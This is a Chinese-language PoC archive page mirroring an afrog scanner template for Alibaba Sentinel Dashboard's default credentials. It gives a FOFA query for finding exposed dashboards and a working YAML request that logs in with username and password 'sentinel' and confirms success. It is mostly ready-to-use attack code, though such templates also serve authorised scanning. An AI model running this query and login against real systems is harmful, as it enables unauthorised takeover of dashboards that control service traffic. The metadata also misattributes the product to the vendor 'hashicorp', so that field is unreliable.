---
title: 'alibaba-sentinel-default-user: Alibaba Sentinel 默认用户'
cve: ''
severity: 高危
type: ''
vendor: hashicorp
product: alibaba sentinel
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/alibaba-sentinel-default-user.yaml
biupoc_url: https://poc.biu.life/ti/LebTdXpmFp5IvFbj-qUKED6RH2NqKgwsU-NtN6JiWl5FY13UEhKPAMV39MKTqxn2KkdQRHe_3S4CKZX0JCG6F5AiPothMR0Sk6bRYw
references:
- https://github.com/alibaba/Sentinel/wiki/%E6%8E%A7%E5%88%B6%E5%8F%B0/a7d25f986cfa55475e8526aec84cbbaee3fd9080
- https://blog.csdn.net/lizz861109/article/details/115859770
- https://zhuanlan.zhihu.com/p/569512349
- https://developer.aliyun.com/article/783342
- https://sentinelguard.io/zh-cn/docs/general-configuration.html
- https://cloud.tencent.com/developer/article/2171651
- https://blog.51cto.com/u_15668812/5532024
- https://github.com/alibaba/Sentinel/wiki/FAQ
- https://comate.baidu.com/zh/page/biaz9dpetny
- https://sentinelguard.io/zh-cn/docs/faq.html
---

# alibaba-sentinel-default-user: Alibaba Sentinel 默认用户

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LebTdXpmFp5IvFbj-qUKED6RH2NqKgwsU-NtN6JiWl5FY13UEhKPAMV39MKTqxn2KkdQRHe_3S4CKZX0JCG6F5AiPothMR0Sk6bRYw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：alibaba sentinel
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="Sentinel-Dashboard"

## PoC

```yaml
id: alibaba-sentinel-default-user

info:
  name: Alibaba Sentinel 默认用户
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: app="Sentinel-Dashboard"
  tags: alibaba,sentinel,default-user
  created: 2024/01/07

rules:
  r0:
    request:
      method: POST
      path: /auth/login?password=sentinel&username=sentinel
      headers:
        Authorization: "Basic Og=="
    expression: response.status == 200 && response.body.bcontains(b'"success":true') && response.body.bcontains(b'"code":0') && response.body.bcontains(b'"msg":"success"')
expression: r0()
```

独立文件：[`pocs/2025/2025_alibaba-sentinel-default-user-alibaba-sentinel-默认用户.yaml`](../../pocs/2025/2025_alibaba-sentinel-default-user-alibaba-sentinel-默认用户.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/alibaba-sentinel-default-user.yaml
- https://github.com/alibaba/Sentinel/wiki/%E6%8E%A7%E5%88%B6%E5%8F%B0/a7d25f986cfa55475e8526aec84cbbaee3fd9080
- https://blog.csdn.net/lizz861109/article/details/115859770
- https://zhuanlan.zhihu.com/p/569512349
- https://developer.aliyun.com/article/783342
- https://sentinelguard.io/zh-cn/docs/general-configuration.html
- https://cloud.tencent.com/developer/article/2171651
- https://blog.51cto.com/u_15668812/5532024
- https://github.com/alibaba/Sentinel/wiki/FAQ
- https://comate.baidu.com/zh/page/biaz9dpetny
- https://sentinelguard.io/zh-cn/docs/faq.html
